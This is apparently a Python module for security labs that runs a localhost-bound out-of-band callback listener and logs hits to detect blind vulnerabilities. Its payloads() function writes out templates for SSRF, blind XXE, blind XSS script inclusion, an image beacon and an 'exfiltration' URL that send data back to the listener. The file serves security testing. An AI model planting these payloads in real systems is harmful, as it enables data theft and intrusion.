"""Local out-of-band (OOB) callback listener for blind lab vulnerabilities.

Binds to 127.0.0.1 by default under a random path. Binding elsewhere
requires an explicit opt-in and returns a clear warning, because the
listener records whatever reaches it.
"""
from __future__ import annotations

import json
import secrets
import threading
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

MAX_BODY = 64 * 1024


def _now() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


class OOBListener:
    def __init__(self, store=None, host: str = "127.0.0.1", port: int = 0,
                 allow_remote: bool = False):
        if host not in ("127.0.0.1", "localhost", "::1") and not allow_remote:
            raise ValueError(
                "Refusing to bind the OOB listener to a non-local address "
                "without explicit opt-in (allow_remote).")
        self.host = host
        self.path_token = secrets.token_urlsafe(12)
        self.hits: list[dict] = []
        self.store = store
        self.warning = ("" if host in ("127.0.0.1", "localhost", "::1") else
                        "Warning: the OOB listener is bound to a non-local "
                        "address and records all requests that reach it.")
        outer = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                pass

            def _handle(self):
                parsed = urlparse(self.path)
                if not parsed.path.startswith("/" + outer.path_token):
                    self.send_response(404)
                    self.end_headers()
                    return
                try:
                    length = int(self.headers.get("Content-Length") or 0)
                except ValueError:
                    length = 0
                length = max(0, min(length, MAX_BODY))
                body = self.rfile.read(length) if length else b""
                hit = {
                    "method": self.command,
                    "path": parsed.path,
                    "query": parsed.query,
                    "params": {k: v[0] for k, v in parse_qs(parsed.query).items()},
                    "headers": {k: v for k, v in self.headers.items()},
                    "body": body.decode("utf-8", "replace"),
                    "remote": self.client_address[0],
                    "created_at": _now(),
                }
                outer.hits.append(hit)
                if outer.store is not None:
                    outer.store.conn.execute(
                        "INSERT INTO oob_hits(method,path,query,headers,body,remote,created_at)"
                        " VALUES(?,?,?,?,?,?,?)",
                        (hit["method"], hit["path"], hit["query"],
                         json.dumps(hit["headers"]), hit["body"],
                         hit["remote"], hit["created_at"]))
                    outer.store.conn.commit()
                payload = b"ok"
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)

            do_GET = _handle
            do_POST = _handle
            do_PUT = _handle

        self._server = ThreadingHTTPServer((host, port), Handler)
        self.port = self._server.server_address[1]
        self._thread: threading.Thread | None = None

    @property
    def base_url(self) -> str:
        return f"http://{self.host}:{self.port}/{self.path_token}"

    def start(self) -> dict:
        if self._thread is None:
            self._thread = threading.Thread(target=self._server.serve_forever,
                                            daemon=True)
            self._thread.start()
        return self.status()

    def stop(self) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread = None

    def status(self) -> dict:
        return {"running": self._thread is not None, "host": self.host,
                "port": self.port, "base_url": self.base_url,
                "warning": self.warning, "hit_count": len(self.hits)}


def payloads(base_url: str) -> list[dict]:
    """Lab payload templates that call back to the listener."""
    base = base_url.rstrip("/")
    return [
        {"name": "SSRF probe", "payload": f"{base}/ssrf?from=target"},
        {"name": "Blind XXE (external entity)",
         "payload": f'<!DOCTYPE r [<!ENTITY xxe SYSTEM "{base}/xxe">]><r>&xxe;</r>'},
        {"name": "Blind XSS (script include)",
         "payload": f'<script src="{base}/xss"></script>'},
        {"name": "Image beacon",
         "payload": f'<img src="{base}/img?d=DATA">'},
        {"name": "CSS import",
         "payload": f'@import url("{base}/css");'},
        {"name": "DNS-style HTTP exfiltration placeholder",
         "payload": f"{base}/exfil?d=DATA"},
    ]
